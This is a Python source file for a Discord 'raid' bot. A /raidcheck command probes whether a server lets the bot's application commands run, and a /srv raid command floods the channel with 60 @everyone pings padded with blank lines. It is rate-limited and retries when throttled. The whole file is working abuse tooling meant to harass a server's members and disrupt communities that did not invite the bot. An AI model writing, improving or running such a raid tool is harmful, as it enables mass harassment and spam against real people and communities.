# language: Python, file: raid_bot.py
# Raid checker + /srv raid — exact @everyone + 100 blank lines.
# Run: DISCORD_TOKEN="YOUR_TOKEN" python3 raid_bot.py

import asyncio
import os
import random
import sys
import time

import discord
from discord import app_commands

TOKEN = os.environ.get("DISCORD_TOKEN", "")
if not TOKEN:
    print("[raid] DISCORD_TOKEN not set.")
    sys.exit(1)

intents = discord.Intents.default()
intents.guilds = True
intents.members = True
intents.message_content = True

client = discord.Client(intents=intents)
tree = app_commands.CommandTree(client)

SPAM_PING_TEXT = """@everyone







































































































































































"""

SPAM_COUNT = 60
GLOBAL_RATE = 25.0
_gate_lock = asyncio.Lock()
_last_request = 0.0
_min_interval = 1.0 / GLOBAL_RATE


async def gate():
    global _last_request
    async with _gate_lock:
        now = time.monotonic()
        wait = _min_interval - (now - _last_request)
        if wait > 0:
            await asyncio.sleep(wait)
        _last_request = time.monotonic()


def is_raidable(interaction: discord.Interaction) -> tuple[bool, str]:
    guild = interaction.guild
    if guild is None:
        return False, "not in a server"

    app_perms = getattr(interaction, "app_permissions", None)
    if app_perms:
        if app_perms.administrator or (app_perms.manage_channels and app_perms.manage_roles):
            return True, "bot has admin/manage perms"

    me = guild.me
    if me is not None:
        p = me.guild_permissions
        if p.administrator or (p.manage_channels and p.manage_roles):
            return True, "bot has admin/manage perms (cached)"

    ch = interaction.channel
    if isinstance(ch, discord.TextChannel):
        try:
            ow = ch.overwrites_for(guild.default_role)
            if ow.use_application_commands is not False:
                return True, "channel allows app commands / external apps"
        except Exception:
            pass

    try:
        if guild.default_role.permissions.use_application_commands:
            return True, "@everyone can use application commands"
    except Exception:
        pass

    return False, "no perms and channel blocks external apps"


@tree.command(name="raidcheck", description="Check if this server is raidable")
@app_commands.allowed_installs(guilds=True, users=True)
@app_commands.allowed_contexts(guilds=True, dms=True, private_channels=True)
async def raidcheck_cmd(interaction: discord.Interaction):
    raidable, reason = is_raidable(interaction)
    if raidable:
        embed = discord.Embed(
            description=f"# ✅ The server is raidable!\n-# {reason}\n-# Run /srv raid to execute.",
            color=0x2ECC71,
        )
    else:
        embed = discord.Embed(
            description=f"# ❌ The server is not raidable!\n-# {reason}",
            color=0xFF0000,
        )
    await interaction.response.send_message(embed=embed, ephemeral=True)


async def spam_task(ch: discord.TextChannel):
    for _ in range(SPAM_COUNT):
        await gate()
        try:
            await ch.send(
                SPAM_PING_TEXT,
                allowed_mentions=discord.AllowedMentions(
                    everyone=True, users=True, roles=True
                ),
            )
        except discord.HTTPException as e:
            if e.status == 429:
                await asyncio.sleep(getattr(e, "retry_after", 1.0))
                continue
            break
        except Exception:
            break
        await asyncio.sleep(random.uniform(0.2, 0.4))


@tree.command(name="srv", description="Server raid command")
@app_commands.describe(action="raid")
@app_commands.choices(action=[app_commands.Choice(name="raid", value="raid")])
@app_commands.allowed_installs(guilds=True, users=True)
@app_commands.allowed_contexts(guilds=True, dms=True, private_channels=True)
async def srv_cmd(interaction: discord.Interaction, action: app_commands.Choice[str]):
    if action.value != "raid":
        return

    raidable, reason = is_raidable(interaction)
    if not raidable:
        embed = discord.Embed(
            description=f"# ❌ The server is not raidable!\n-# {reason}",
            color=0xFF0000,
        )
        await interaction.response.send_message(embed=embed, ephemeral=True)
        return

    await interaction.response.defer(ephemeral=True)

    ch = interaction.channel
    if isinstance(ch, discord.TextChannel):
        asyncio.create_task(spam_task(ch))

    try:
        await interaction.followup.send("✅ raid started", ephemeral=True)
    except Exception:
        pass


@client.event
async def setup_hook():
    try:
        synced = await tree.sync()
        print(f"[raid] global sync: {len(synced)} command(s)")
    except Exception as e:
        print(f"[raid] sync failed: {e}")


@client.event
async def on_ready():
    print(f"[raid] READY {client.user} ({client.user.id}) · guilds: {len(client.guilds)}")


if __name__ == "__main__":
    client.run(TOKEN)
